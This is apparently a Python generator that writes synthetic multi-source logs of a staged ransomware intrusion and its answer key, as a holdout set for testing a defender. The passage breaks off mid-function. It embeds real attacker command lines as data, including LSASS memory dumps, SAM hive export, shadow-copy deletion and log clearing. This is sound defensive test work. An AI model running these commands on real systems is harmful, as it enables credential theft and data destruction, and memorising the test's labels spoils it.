#!/usr/bin/env python3
"""Independent holdout set for testing the defender. Standard library only, no network.

    python3 generate_holdout.py --seed 1              # six scenarios into attack_holdout/
    python3 generate_holdout.py --only 03 --seed 9    # one scenario, everything about it re-rolled

Nothing here attacks anything: it only writes synthetic log records. The layout is that of attack_data/
(see generate_attacks.py). Differences:

* Three thinned baseline days (Nov 9-11, about half of the real records; what is rare is always kept),
  then the live day Nov 12, built from the range's real live day. The attack is only on the live day.
* labels.json has the keys of attack_data (attacked_hosts = machines entered, not merely encrypted) plus "encrypted_hosts", "run", "footholds", "persistence", "implants",
  "credentials_exposed", "rollout", "shared_indicators" and "benign_lookalikes".
* Only event types seen in raw_data are written. Values never seen there are listed in "unseen_values".
"""
import argparse
import bisect
import collections
import datetime as dt
import hashlib
import json
import pathlib
import random
import shutil
from concurrent.futures import ProcessPoolExecutor

import generate_attacks as ga

HERE = pathlib.Path(__file__).resolve().parent
BASE, LIVE = ("2026-11-09", "2026-11-10", "2026-11-11"), "2026-11-12"
SOURCES, S32, PS, OFFICE, SYSTEM = ga.SOURCES, ga.SYS32, ga.PS, ga.OFFICE, ga.SYSTEM
ADMIN, EXPLORER, CMD, CHROME = "CORP\\Administrator", "C:\\Windows\\explorer.exe", ga.SYS32 + "cmd.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
WMI, SVCHOST, SERVICES = S32 + "wbem\\WmiPrvSE.exe", S32 + "svchost.exe", S32 + "services.exe"
FMT = "%Y-%m-%dT%H:%M:%SZ"
KEEP, KEEP_FW, KEEP_WEB = .48, .42, .30           # share of ordinary baseline records kept
UNSEEN = ["4625 with logon type 10", "4769 with weak encryption (0x17)", "zeek/sysmon connection ports other than 443/445 (3389, 5985, 135, 22)", "firewall direction 'inbound'", "4624/4778 address outside the company network",
          "http method POST in the zeek http log", "4769 service names other than the six usual ones", "lsass access masks other than 0x1000/0x1438"]


class P(dict):
    """A running process. Children link to it by pid, and share its logon id."""
    __getattr__ = dict.__getitem__


class World(ga.World):
    def _background(self):
        rng = self.rng
        live = sorted((r["timestamp"], r["process_id"]) for r in self.logs["sysmon"] if r["event_id"] == 1 and r["timestamp"][:10] == LIVE)
        self.pid_t, self.pid_v = [t for t, _ in live], [p for _, p in live]
        self.hash = {r["image"]: r["hashes"]["SHA256"] for r in self.logs["sysmon"] if r["event_id"] == 1}
        self.free = [i for i in self.free if i < 482_292]          # real baseline ids lie below the live ones
        self.used_pid, self.deferred, self.lookalikes, self.stages = set(), [], [], []
        self.footholds, self.persistence, self.implants, self.creds = [], [], [], []
        self.indicators, self.shared, self.accounts, self.entered, self.rolled = [], [], [], [], None
        self.samples = collections.defaultdict(list)                # real records reused as benign look-alikes
        for r in self.logs["sysmon"] + self.logs["eventlog"]:
            if r["timestamp"][:10] != LIVE: self.samples[r["event_id"]].append(r)
        self._thin(rng)

    # -- background ---------------------------------------------------------------------------
    def _thin(self, rng):
        """Keep about half of each baseline day. Records that share a process or logon stay together."""
        salt = str(rng.random())
        coin = lambda key, p: int(hashlib.md5((salt + repr(key)).encode()).hexdigest()[:8], 16) / 0xffffffff < p
        cmds = collections.Counter(r["command_line"] for r in self.logs["sysmon"] if r["event_id"] == 1)
        first = {k: min(r["timestamp"] for r in v) for k, v in self.logs.items() if v}
        for k, rows in self.logs.items():
            keep, spare = [], []
            for r in rows:
                day, ev = r["timestamp"][:10], r.get("event_id")
                if day == LIVE:
                    keep.append(r); continue
                rare = k == "defender" or ev in (4698, 4625, 4768, 7045, 10) or (ev == 1 and cmds[r["command_line"]] < 200)
                ident = r.get("logon_id") or r.get("process_id") or r.get("client_address") or r["_id"]
                if rare or coin((day, r["host"], ident) if k in ("sysmon", "eventlog") else r["_id"], KEEP_FW if k == "firewall" else KEEP_WEB if k == "weblogs" else KEEP): keep.append(r)
                elif day == BASE[1]: spare.append(r)
            # Nov 9 starts late in the raw pull; fill its morning from the unused half of Nov 10
            for r in spare:
                moved = r["timestamp"].replace(BASE[1], BASE[0])
                if moved < first[k]: keep.append(dict(r, timestamp=moved, _id=self.free.pop()))
            self.logs[k] = keep

    def _live_day(self, end):
        """The real live day is known until noon. Later hours repeat it with new times, ids and ports.
        The raw live day lacks 4688, DNS-server and web records; without them, attack records of these
        kinds would stand out for the wrong reason, so matching benign ones are added."""
        rng, noon = self.rng, LIVE + "T12:00:00Z"
        for k in SOURCES:
            old = [r for r in self.logs[k] if r["timestamp"][:10] == LIVE and "_atk" not in r and "_dec" not in r]
            if k == "weblogs":
                old = [dict(r, timestamp=r["timestamp"].replace(BASE[2], LIVE)) for r in self.logs[k] if r["timestamp"][:10] == BASE[2] and rng.random() < .5]
                self.logs[k] += old; continue
            late = {id(r) for r in old if r["timestamp"] >= noon}
            self.logs[k] = [r for r in self.logs[k] if id(r) not in late]
            for r in old:
                if id(r) in late: continue
                t = dt.datetime.strptime(r["timestamp"], FMT) + dt.timedelta(hours=12)
                c = dict(r)
                if k == "network": c["uid"] = self.uid()
                for f in ("id.orig_p", "src_port", "source_port"):
                    if f in c: c[f] = rng.randint(49152, 65535)
                for f in ("process_id", "parent_process_id", "source_process_id"):
                    if f in c: c[f] = 2000 + (c[f] - 2000 + 8792) % 28000
                if t.strftime("%Y-%m-%d") == LIVE:
                    c["timestamp"] = (t + dt.timedelta(seconds=(hash_int(r["_id"]) % 5))).strftime(FMT); self.logs[k].append(c)
        for r in [r for r in self.logs["sysmon"] if r["timestamp"][:10] == LIVE and "_atk" not in r and "_dec" not in r]:
            if r["event_id"] == 1 and rng.random() < .5:
                self.logs["eventlog"].append(self.audit_process(r))
            elif r["event_id"] == 3:
                z, f = self.flow(r["source_ip"], r["source_port"], r["destination_ip"], 443, rng.uniform(.1, 5), rng.randint(400, 3000), rng.randint(2000, 90000))
                self.logs["network"].append(dict(z, timestamp=r["timestamp"])); self.logs["firewall"].append(dict(f, timestamp=r["timestamp"]))
        dc = self.dc
        for r in [r for r in self.logs["network"] if r["log"] == "dns" and r["timestamp"][:10] == LIVE]:
            self.logs["dnsserver"].append(shape("dnsserver", dc, r["timestamp"], dict(event_id=256, client_ip=r["id.orig_h"], query_name=r["query"], query_type="A",
                                                response=r["answers"], rcode="NOERROR"), {k: r[k] for k in ("_atk", "_dec") if k in r}))
        for k in SOURCES: self.logs[k] = [r for r in self.logs[k] if r["timestamp"][:19] <= end[:19]]

    # -- one action = the matching records in every log that would see it -------------------------
    def put(self, kind, host, fields, stage=None, decoy=None):
        mark = {"_dec": decoy} if decoy is not None else {"_atk": len(self.stages) - 1 if stage is None else stage}
        self.logs[kind].append(shape(kind, host, self.t.strftime(FMT), fields, mark))

    def stage(self, name, technique, what, needs_host=None, needs_account=None):
        super().stage(name, technique, what)
        self.stages[-1].update(needs_host=needs_host, needs_account=needs_account)
        return len(self.stages) - 1

    def at(self, clock):
        self.t = dt.datetime.fromisoformat(f"{LIVE}T{clock}")

    def newpid(self, host):
        """Pids in the range rise steadily with time, so a random one would stand out."""
        i = bisect.bisect(self.pid_t, self.t.strftime(FMT)) - 1; shift = 0
        if self.t.hour >= 12:
            i = bisect.bisect(self.pid_t, (self.t - dt.timedelta(hours=12)).strftime(FMT)) - 1; shift = 8792
        pid = 2000 + (self.pid_v[max(i, 0)] - 2000 + shift + self.rng.randint(1, 60)) % 28000
        while (host, pid) in self.used_pid: pid += 1
        self.used_pid.add((host, pid)); return pid

    def running(self, host, image, user=None):
        """A process that was already there (started before the visible logs)."""
        return P(host=host, image=image, pid=self.newpid(host), user=user or self.user[host], lid="0x3e7" if user == SYSTEM else hex(self.rng.randint(0x10000, 0xffffff)), cmd="")

    def audit_process(self, r):
        marks = {k: r[k] for k in ("_atk", "_dec") if k in r}
        f = dict(event_id=4688, new_process_name=r["image"], parent_process_name=r["parent_image"], command_line=r["command_line"], subject_user=r["user"],
                 new_process_id=r["process_id"], creator_process_id=r["parent_process_id"])
        if "logon_id" in r: f["logon_id"] = r["logon_id"]
        return shape("eventlog", r["host"], r["timestamp"], f, marks)

    def run(self, parent, image, cmd=None, user=None, lid=None, **kw):
        user = user or parent.user
        lid = lid or ("0x3e7" if user == SYSTEM else parent.lid if user == parent.user else hex(self.rng.randint(0x10000, 0xffffff)))
        p = P(host=parent.host, image=image, pid=self.newpid(parent.host), user=user, lid=lid, cmd=cmd or f'"{image}"', ppid=parent.pid, parent=parent.image, start=self.t.strftime(FMT))
        self.hash.setdefault(image, "%064x" % self.rng.getrandbits(256))
        self.put("sysmon", p.host, dict(event_id=1, image=image, parent_image=parent.image, command_line=p.cmd, user=user, process_id=p.pid, parent_process_id=parent.pid,
                                        hashes={"SHA256": self.hash[image]}, logon_id=lid), **kw)
        self.logs["eventlog"].append(self.audit_process(self.logs["sysmon"][-1]))
        return p

    def write(self, p, path, **kw):
        self.put("sysmon", p.host, dict(event_id=11, image=p.image, target_filename=path, user=p.user, process_id=p.pid), **kw)

    def lookup(self, p, name, answer, **kw):
        self.put("sysmon", p.host, dict(event_id=22, image=p.image, query_name=name, query_results=answer, user=p.user, process_id=p.pid), **kw)
        self.put("network", "zeek-sensor", {"log": "dns", "uid": self.uid(), "id.orig_h": self.ip[p.host], "query": name, "qtype_name": "A", "answers": answer}, **kw)

    def flow(self, src, sport, dst, port, secs, out, back, inbound=False):
        z = shape("network", "zeek-sensor", "", {"log": "conn", "uid": self.uid(), "id.orig_h": src, "id.orig_p": sport, "id.resp_h": dst, "id.resp_p": port, "proto": "tcp",
            "service": {443: "ssl", 445: "smb", 80: "http", 3389: "rdp", 22: "ssh", 5985: "http", 135: "dce_rpc"}.get(port, "-"), "duration": round(secs, 2),
            "orig_bytes": int(out), "resp_bytes": int(back), "conn_state": "SF"}, {})
        f = shape("firewall", "fw-01", "", dict(action="allow", src_ip=src, src_port=sport, dst_ip=dst, dst_port=port, protocol="tcp", direction="inbound" if inbound else "outbound",
            rule="allow-web" if port in (80, 443) and self.rng.random() < .95 else "default-allow", application="ssl" if port in (80, 443) else "unknown"), {})
        return z, f

    def conn(self, src, dst, port=443, out=512, back=148, secs=.35, inbound=False, **kw):
        """src: a process, or an address outside the network."""
        r = self.rng; j = lambda v: v * r.uniform(.8, 1.2); proc = isinstance(src, P); sip = self.ip[src.host] if proc else src; sport = r.randint(49152, 65535)
        dip = self.ip.get(dst, dst); z, f = self.flow(sip, sport, dip, port, j(secs), j(out), j(back), inbound)
        for k, rec in (("network", z), ("firewall", f)):
            if k == "network" or inbound or dip not in self.inside():
                rec = {a: b for a, b in rec.items() if a not in ("source", "host", "timestamp", "channel", "_id")}
                self.put(k, "zeek-sensor" if k == "network" else "fw-01", rec, **kw)
        if proc:
            self.put("sysmon", src.host, dict(event_id=3, image=src.image, process_id=src.pid, user=src.user, protocol="tcp", source_ip=sip, source_port=sport, destination_ip=dip, destination_port=port), **kw)

    def inside(self):
        if not hasattr(self, "_in"): self._in = set(self.ip.values())
        return self._in

    def http(self, p, dst, name, uri, method="GET", agent=None, code=200, **kw):
        self.put("network", "zeek-sensor", {"log": "http", "uid": self.uid(), "id.orig_h": self.ip[p.host], "id.resp_h": dst, "host_header": name, "uri": uri, "method": method,
                 "user_agent": agent or ga.CHROME_UA, "status_code": code}, **kw)

    def event(self, host, eid, stage=None, decoy=None, **f):
        self.put("eventlog", host, dict(event_id=eid, **f), stage, decoy)

    def auth(self, src, dst, user, kind=3, how=None, admin=True, **kw):
        """Logon on dst from host or address src. Returns the logon id."""
        if "decoy" not in kw and dst not in self.entered: self.entered.append(dst)
        r = self.rng; sip = self.ip.get(src, src); lid = hex(r.randint(0x10000, 0xffffff)); how = how or r.choice(["ntlm", "kerberos"])
        if how == "ntlm": self.event(self.dc, 4776, target_user=user, workstation=src if src in self.ip else "-", status="0x0", auth_package="MICROSOFT_AUTHENTICATION_PACKAGE_V1_0", **kw)
        else: self.event(self.dc, 4769, target_user=user, service_name=("TERMSRV/" if kind == 10 else "cifs/") + ("DC01" if dst == self.dc else dst),
                        ip_address=sip, result_code="0x0", ticket_encryption="0x12", **kw)
        self.event(dst, 4624, target_user=user, logon_type=kind, ip_address=sip, logon_process="User32" if kind == 10 else "NtLmSsp", logon_id=lid, **kw)
        if admin: self.event(dst, 4672, target_user=user, privileges="SeDebugPrivilege,SeTcbPrivilege,SeBackupPrivilege", logon_id=lid, **kw)
        if kind == 10: self.event(dst, 4778, account_name=user, client_address=sip, session_name="RDP-Tcp", **kw)
        return lid

    def share(self, p, name, access="Read", size=400_000, user=None, **kw):
        self.event("SRV-FILE01", 5140, target_user=user or p.user, ip_address=self.ip[p.host], share_name="\\\\SRV-FILE01\\" + name, access=access, **kw)
        self.conn(p, "SRV-FILE01", 445, *((size, 9000) if access != "Read" else (9000, size)), secs=9, **kw)

    def lsass(self, p, mask="0x1438", **kw):
        self.put("sysmon", p.host, dict(event_id=10, source_image=p.image, target_image=S32 + "lsass.exe", granted_access=mask, user=SYSTEM, source_process_id=p.pid), **kw)

    # -- bookkeeping for the answer key ---------------------------------------------------------------
    def foothold(self, p, c2, note="", implant=True):
        now = self.t.strftime(FMT)
        if p.host not in self.entered: self.entered.append(p.host)
        self.footholds.append({"host": p.host, "start": now, "account": p.user, "c2": list(c2), "pids": [p.pid], "note": note, "stage": len(self.stages)})
        self.implants.append({"host": p.host, "pid": p.pid, "image": p.image, "name": p.image.rsplit("\\", 1)[-1], "command_line": p.cmd, "user": p.user, "parent_image": p.get("parent"),
                              "parent_pid": p.get("ppid"), "start": now, "c2": list(c2), "legitimate_program": not implant})
        for a in c2:
            if a not in self.indicators + self.shared: self.indicators.append(a)
        self.own(p.user)

    def own(self, user):
        if user != SYSTEM and user not in self.accounts: self.accounts.append(user)

    def steal(self, account, host, how):
        self.own(account)
        if account not in [c["account"] for c in self.creds]:
            tier = "domain_admin" if account == ADMIN else "local_admin" if account.startswith("CORP\\svc_") else "user"
            self.creds.append({"account": account, "tier": tier, "time": self.t.strftime(FMT), "host": host, "how": how, "stage": len(self.stages)})

    def persist(self, p, kind, command, name):
        """kind: scheduled_task, service, run_key, startup_folder, wmi_subscription"""
        seen = True
        if kind == "scheduled_task":
            self.run(p, S32 + "schtasks.exe", f'schtasks.exe /create /tn "{name}" /tr "{command}" /sc {self.rng.choice(["onlogon", "hourly", "daily /st 09:00"])} /f')
            self.event(p.host, 4698, task_name=name, command=command, subject_user=p.user)
        elif kind == "service":
            self.event(p.host, 7045, service_name=name, image_path=command, service_type="user mode service", start_type="auto start", subject_user="LocalSystem" if p.user == SYSTEM else p.user)
        elif kind == "run_key":
            self.run(p, S32 + "reg.exe", f'reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v {name} /t REG_SZ /d "{command}" /f')
        elif kind == "startup_folder":
            path = f"C:\\Users\\{p.user[5:]}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\{name}.lnk"; self.write(p, path); name = path
        else:
            self.run(p, PS, f"powershell -NoProfile -Command \"Register-WmiEvent -Query 'SELECT * FROM __InstanceModificationEvent WITHIN 1800' -SourceIdentifier {name} -Action {{ & '{command}' }}\"")
        self.persistence.append({"host": p.host, "type": kind, "name": name, "command": command, "path": command, "user": p.user, "created": self.t.strftime(FMT), "stage": len(self.stages)})
        self.wait(2, 9)

    # -- running things in the background until the attack ends --------------------------------------------
    def later(self, fn):
        """fn(end) writes a parallel stream (C2) for the current stage, from now until the end."""
        start, n = self.t, len(self.stages) - 1
        self.deferred.append((start, n, fn))

    def https_c2(self, p, name, ip, every, jitter, look=5, header=True, size=(620, 900), burst=.06, agent=None, until=None, dns=True):
        r = self.rng; uris = [f"/{r.choice(['api', 'v2', 'static', 'cdn', 'sync'])}/{r.choice(['status', 'config', 'health', 'events', 'client', 'updates'])}" for _ in range(3)]
        def go(end, stage):
            i = 0
            while self.t < min(end, until or end):
                if name and dns and i % look == 0: self.lookup(p, name, ip, stage=stage)
                if name and header and (i % look == 0 or r.random() < .2): self.http(p, ip, name, r.choice(uris), agent=agent, stage=stage)
                big = r.random() < burst
                self.conn(p, ip, 443, size[0] * (r.uniform(20, 200) if big else 1), size[1] * (r.uniform(1, 40) if big else 1), 6 if big else .4, stage=stage)
                self.wait(max(1, every * (1 - jitter)), every * (1 + jitter)); i += 1
        self.later(go)

    def dns_c2(self, p, zone, every, jitter, style, busy=.05, until=None):
        r = self.rng; alphabet = "abcdefghijklmnopqrstuvwxyz234567" if style != "hex" else "0123456789abcdef"
        size = {"long": (40, 58), "hex": (24, 32), "short": (8, 14)}[style]
        def name():
            parts = ["".join(r.choices(alphabet, k=r.randint(*size))) for _ in range(2 if style == "hex" and r.random() < .4 else 1)]
            return ".".join(parts + [zone])
        def go(end, stage):
            while self.t < min(end, until or end):
                for _ in range(r.randint(8, 25) if r.random() < busy else 1):
                    self.lookup(p, name(), f"{r.choice([10, 100, 172, 203])}.{r.randint(0, 255)}.{r.randint(0, 255)}.{r.randint(1, 254)}", stage=stage); self.wait(.3, 2)
                self.wait(max(1, every * (1 - jitter)), every * (1 + jitter))
        self.later(go)

    def finish(self):
        end = self.t; self.attack_end = end
        for start, n, fn in self.deferred:
            self.t = start; fn(end, n)
        self.t = end


def hash_int(x):
    return int(hashlib.md5(str(x).encode()).hexdigest()[:8], 16)


def shape(kind, host, when, fields, mark):
    """A record with the fields, in the order, of the range's own logs."""
    fields = dict(fields)
    src = {"eventlog": "security", "dnsserver": "dnssrv", "network": "zeek", "weblogs": "weblog"}.get(kind, kind)
    chan = {"eventlog": "Security", "sysmon": "Microsoft-Windows-Sysmon/Operational", "dnsserver": "Microsoft-Windows-DNSServer/Analytical", "defender": "Microsoft-Windows-Windows Defender/Operational"}.get(kind)
    head = {"source": src, "log": fields.pop("log"), "timestamp": when, "host": host} if "log" in fields else {"source": src, "host": host, "timestamp": when}
    if chan: head["channel"] = chan
    return {**head, **fields, "_id": None, **mark}


# -- pieces the scenarios choose from ------------------------------------------------------------------
VENDORS = ["Nortek", "Halcyon", "Brightpath", "Veridia", "Lumenor", "Castellan", "Orbitek", "Pinegrove", "Quillon", "Tessera"]
NOUNS = ["Assist", "Notifier", "Bridge", "Helper", "Launcher", "Indexer", "Courier", "Tray", "Beam", "Relay"]


def pick_domain(w):
    r = w.rng
    a = r.choice(["assets", "gateway", "portal", "telemetry", "content", "edge", "status", "docs", "session", "media", "relay", "config"])
    b = r.choice(["harborline", "northquay", "silverfen", "oakmere", "bluecairn", "redwick", "fernhollow", "stonegate", "kitebridge", "marlowe"])
    return r.choice([f"{a}.{b}{r.randint(2, 99)}.com", f"{a}-{b}.net", f"{b}-{a}.io", f"{b}{a}.app", f"{a}{r.randint(1, 9)}.{b}.cloud", f"{b}.services"])


def names(w):
    v, n = w.rng.choice(VENDORS), w.rng.choice(NOUNS)
    return v, v + n


def implant_plan(w, user, server=False):
    """(files written, program started, command line)"""
    v, n = names(w); u = user[5:] if user.startswith("CORP\\") else "Public"
    d = w.rng.choice([f"C:\\ProgramData\\{v}", f"C:\\Program Files (x86)\\{v}"]) if server or user == SYSTEM else w.rng.choice([f"C:\\Users\\{u}\\AppData\\Local\\{v}", f"C:\\Users\\{u}\\AppData\\Roaming\\{v}"])
    kind = w.rng.choice(["exe", "rundll32", "regsvr32", "sideload", "msbuild", "pythonw"])
    if kind == "exe": e = f"{d}\\{n}.exe"; return kind, [e], e, f'"{e}"'
    if kind == "rundll32": f = f"{d}\\{n.lower()}.dat"; return kind, [f], S32 + "rundll32.exe", f"rundll32.exe {f},#{w.rng.randint(1, 4)}"
    if kind == "regsvr32": f = f"{d}\\{n.lower()}.ocx"; return kind, [f], S32 + "regsvr32.exe", f"regsvr32.exe /s {f}"
    if kind == "sideload": e = f"{d}\\OneDriveStandaloneUpdater.exe"; return kind, [e, f"{d}\\{w.rng.choice(['version', 'wtsapi32', 'cryptbase'])}.dll"], e, f'"{e}"'
    if kind == "msbuild": f = f"{d}\\{n.lower()}.csproj"; return kind, [f], "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe", f"MSBuild.exe /nologo /noconsolelogger {f}"
    e = f"{d}\\pythonw.exe"; return kind, [e, f"{d}\\{n.lower()}.pyw"], e, f'"{e}" {d}\\{n.lower()}.pyw'


def plant(w, p, c2, note="", server=False):
    kind, files, image, cmd = implant_plan(w, p.user, server)
    for f in files: w.write(p, f); w.wait(.5, 2)
    w.wait(1, 6); imp = w.run(p, image, cmd); w.foothold(imp, c2, note or kind); return imp


def persist_any(w, p, kinds=None):
    kind = w.rng.choice(kinds or ["scheduled_task", "service", "run_key", "startup_folder", "wmi_subscription"]); v, n = names(w)
    name = w.rng.choice([f"\\{v}\\{n}", f"\\Microsoft\\Windows\\{n}", f"\\{n}Task"]) if kind == "scheduled_task" else n
    w.persist(p, kind, p.cmd, name)


def discover(w, p, n=5, gap=(15, 90)):
    pool = [("whoami.exe", "whoami /groups"), ("nltest.exe", "nltest /domain_trusts"), ("net.exe", 'net group "Domain Admins" /domain'), ("quser.exe", "quser"), ("systeminfo.exe", "systeminfo"),
            ("arp.exe", "arp -a"), ("klist.exe", "klist"), ("cmdkey.exe", "cmdkey /list"), ("net.exe", "net view /domain"), ("tasklist.exe", "tasklist /v"), ("ipconfig.exe", "ipconfig /displaydns"),
            ("nltest.exe", "nltest /dclist:corp.local"), ("net.exe", "net accounts /domain"), ("findstr.exe", "findstr /si password *.xml *.ini *.config")]
    for exe, cmd in w.rng.sample(pool, n): w.run(p, S32 + exe, cmd); w.wait(*gap)
    if w.rng.random() < .5: w.conn(p, w.dc, 445, 4000, 60000, 2)


def take_credentials(w, p, accounts, avoid=()):
    """Several ways to read credentials; only what the range's event types can show."""
    r = w.rng; how = r.choice([m for m in ("comsvcs", "procdump", "taskmgr", "sam_hive", "implant_reads_lsass", "werfault_silent_exit") if m not in avoid]); dump = f"C:\\Windows\\Temp\\{r.choice(['dbg', 'mem', 'trace', 'perf'])}{r.randint(10, 9999)}.{r.choice(['bin', 'dmp', 'tmp', 'log'])}"
    sysp = P(p, user=SYSTEM, lid="0x3e7")
    if how == "comsvcs": q = w.run(sysp, S32 + "rundll32.exe", f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump {r.randint(600, 900)} {dump} full"); w.lsass(q, "0x1438"); w.write(q, dump)
    elif how == "procdump": q = w.run(sysp, "C:\\Windows\\Temp\\pd64.exe", f"pd64.exe -accepteula -ma lsass.exe {dump}"); w.lsass(q, "0x1fffff"); w.write(q, dump)
    elif how == "taskmgr": q = w.run(p, S32 + "Taskmgr.exe", "taskmgr.exe /4"); w.wait(8, 20); w.lsass(q, "0x1438"); w.write(q, f"C:\\Users\\{p.user[5:]}\\AppData\\Local\\Temp\\lsass.DMP" if p.user != SYSTEM else dump)
    elif how == "sam_hive":
        for hive in ("SAM", "SECURITY", "SYSTEM"): q = w.run(sysp, S32 + "reg.exe", f"reg.exe save HKLM\\{hive} C:\\Windows\\Temp\\{hive.lower()}.sav /y"); w.write(q, f"C:\\Windows\\Temp\\{hive.lower()}.sav"); w.wait(1, 4)
    elif how == "werfault_silent_exit": q = w.run(sysp, S32 + "WerFault.exe", f"WerFault.exe -u -p {r.randint(600, 900)} -ip {p.pid} -s 1024"); w.lsass(q); w.write(q, f"C:\\ProgramData\\Microsoft\\Windows\\WER\\ReportQueue\\lsass_{r.randint(10, 99)}.dmp")
    else: w.lsass(p, r.choice(["0x1010", "0x1410", "0x1438"]))
    w.wait(20, 90)
    for a in accounts: w.steal(a, p.host, how)
    return how


def move(w, p, dst, account, how=None):
    """Remote execution on dst from process p. Returns the shell process on dst."""
    r = w.rng; how = how or r.choice(["wmi", "winrm", "remote_task", "service", "dcom"]); src = p.host
    if how == "rdp":
        w.run(p, S32 + "mstsc.exe", f"mstsc.exe /v:{dst}"); w.wait(5, 15); w.conn(p, dst, 3389, 300_000, 4_000_000, 600); lid = w.auth(src, dst, account, 10); w.wait(8, 25)
        return w.run(w.running(dst, EXPLORER, account), CMD, '"C:\\Windows\\System32\\cmd.exe"', lid=lid)
    if how == "wmi":
        w.run(p, S32 + "wbem\\WMIC.exe", f'wmic /node:{dst} process call create "cmd.exe /c ver"'); w.conn(p, dst, 135, 1800, 1500, .4); lid = w.auth(src, dst, account); w.wait(1, 4)
        return w.run(w.running(dst, WMI, SYSTEM), CMD, "cmd.exe /Q /c ver", user=account, lid=lid)
    if how == "winrm":
        w.conn(p, dst, 5985, 9000, 21_000, 5); lid = w.auth(src, dst, account); w.wait(1, 3)
        host = w.run(w.running(dst, SVCHOST, SYSTEM), S32 + "winrshost.exe", "winrshost.exe -Embedding", user=account, lid=lid); return w.run(host, CMD, "cmd.exe /C systeminfo")
    if how == "dcom":
        w.conn(p, dst, 135, 2400, 1900, .5); lid = w.auth(src, dst, account); w.wait(1, 3)
        return w.run(w.running(dst, S32 + "mmc.exe", account), CMD, "cmd.exe /c hostname", user=account, lid=lid)
    v, n = names(w); w.conn(p, dst, 445, 420_000, 5000, 3); lid = w.auth(src, dst, account); w.wait(1, 4)
    if how == "remote_task":
        cmd = "C:\\Windows\\System32\\cmd.exe /c ver"; w.run(p, S32 + "schtasks.exe", f'schtasks.exe /create /s {dst} /ru SYSTEM /tn "{n}" /tr "{cmd}" /sc once /st 00:00 /f')
        w.event(dst, 4698, task_name="\\" + n, command=cmd, subject_user=account); w.wait(2, 6); return w.run(w.running(dst, SVCHOST, SYSTEM), CMD, "cmd.exe /c ver")
    name = "".join(r.choices("abcdefghijklmnopqrstuvwxyz", k=8)) if r.random() < .5 else n
    w.run(p, S32 + "sc.exe", f'sc.exe \\\\{dst} create {name} binPath= "%COMSPEC% /c ver" start= demand')
    w.event(dst, 7045, service_name=name, image_path="%COMSPEC% /c ver", service_type="user mode service", start_type="demand start", subject_user=account); w.wait(1, 3)
    return w.run(w.running(dst, SERVICES, SYSTEM), CMD, "cmd.exe /c ver")


def impair(w, p, n=2):
    pool = [("vssadmin.exe", "vssadmin.exe delete shadows /all /quiet"), ("wbadmin.exe", "wbadmin.exe delete catalog -quiet"), ("bcdedit.exe", "bcdedit.exe /set {default} recoveryenabled no"),
            ("wevtutil.exe", "wevtutil.exe cl System"), ("wbem\\WMIC.exe", "wmic shadowcopy delete"), ("net.exe", "net stop VSS /y")]
    for exe, cmd in w.rng.sample(pool, n): w.run(p, S32 + exe, cmd); w.wait(.5, 3)


def rollout(w, p, account, how=None, gap=(6, 30), files=(5, 10), servers=True, lull=.1, quiet=False):
    """The end goal: the same program started on every machine from a server or the domain controller."""
    r = w.rng; how = how or r.choice(["gpo_task", "remote_task", "service"]); v, n = names(w); ext = "." + "".join(r.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=r.randint(4, 7)))
    exe = r.choice(["C:\\Windows\\Temp", "C:\\ProgramData\\" + v, "C:\\Users\\Public"]) + "\\" + r.choice([n, f"setup{r.randint(10, 99)}", v.lower() + "svc"]) + ".exe"
    task = "\\" + r.choice([v, "Microsoft\\Windows", "IT"]) + "\\" + n
    w.stage("Ransomware pushed to every machine", "T1484.001 / T1486" if how == "gpo_task" else "T1053.005 / T1486", f"Method {how}: the same program starts everywhere from {p.host}, and files get the ending {ext}.", p.host, account)
    begin = w.t.strftime(FMT); hit = []; entered = list(w.entered)
    if how == "gpo_task":
        gpo = "{%08X-%04X-%04X-%04X-%012X}" % tuple(r.getrandbits(b) for b in (32, 16, 16, 16, 48)); root = f"C:\\Windows\\SYSVOL\\domain\\Policies\\{gpo}\\Machine"
        w.write(p, root + f"\\Scripts\\{exe.rsplit(chr(92), 1)[1]}"); w.wait(5, 30); w.write(p, root + "\\Preferences\\ScheduledTasks\\ScheduledTasks.xml"); w.wait(60, 200) if gap[1] > 5 else w.wait(10, 25)
        w.run(p, S32 + "gpupdate.exe", "gpupdate.exe /force"); w.wait(5, 20)
    order = [h for h in w.ws if h != p.host] + ([h for h in w.ip if h[:3] == "SRV" and h != p.host] if servers else []); r.shuffle(order); order.append(p.host)
    if w.dc != p.host: order.append(w.dc)
    for h in order:
        if h != p.host:
            if how == "gpo_task":
                if h != w.dc: w.conn(w.running(h, SVCHOST, SYSTEM), w.dc, 445, 3000, 900_000, 1.5)
                w.event(h, 4698, task_name=task, command=exe, subject_user="LocalSystem")
            else:
                w.conn(p, h, 445, 910_000, 5000, 2); w.auth(p.host, h, account)
                if how == "remote_task": w.event(h, 4698, task_name=task, command=exe, subject_user=account)
                else: w.event(h, 7045, service_name=n, image_path=exe, service_type="user mode service", start_type="demand start", subject_user=account)
        w.wait(1, 3); q = w.run(w.running(h, SERVICES if how == "service" else SVCHOST, SYSTEM), exe, exe)
        hit.append({"host": h, "time": w.t.strftime(FMT), "pid": q.pid})
        if not quiet: impair(w, q, r.randint(1, 2))
        u = w.user[h][5:]
        for _ in range(r.randint(*files)): w.write(q, f"C:\\Users\\{u}\\Documents\\{r.choice(['Budget', 'Plan', 'Notes', 'Review', 'Report'])}_{r.randint(10, 99)}.docx{ext}"); w.wait(.1, .8)
        if not quiet: w.write(q, f"C:\\Users\\Public\\Desktop\\{r.choice(['RESTORE', 'README', 'HOW_TO_DECRYPT'])}.txt")
        w.wait(*gap)
        if r.random() < lull: w.wait(gap[1], gap[1] * 4)
    w.entered = entered; w.own(account); w.rolled = {"method": how, "from_host": p.host, "account": account, "program": exe, "task_or_service": None if how == "service" else task, "extension": ext, "start": begin, "hosts": hit}


def phish(w, host, user):
    """First program on a workstation. Returns the process that will fetch or start the implant."""
    r = w.rng; u = user[5:]; how = r.choice(["zip_lnk", "onenote", "xll", "fake_captcha", "html_smuggled_js", "msi_link"]); doc = r.choice(["Statement", "Delivery_note", "Payslip", "Contract_draft", "Meeting_agenda", "Benefits_2027"]) + f"_{r.randint(100, 9999)}"
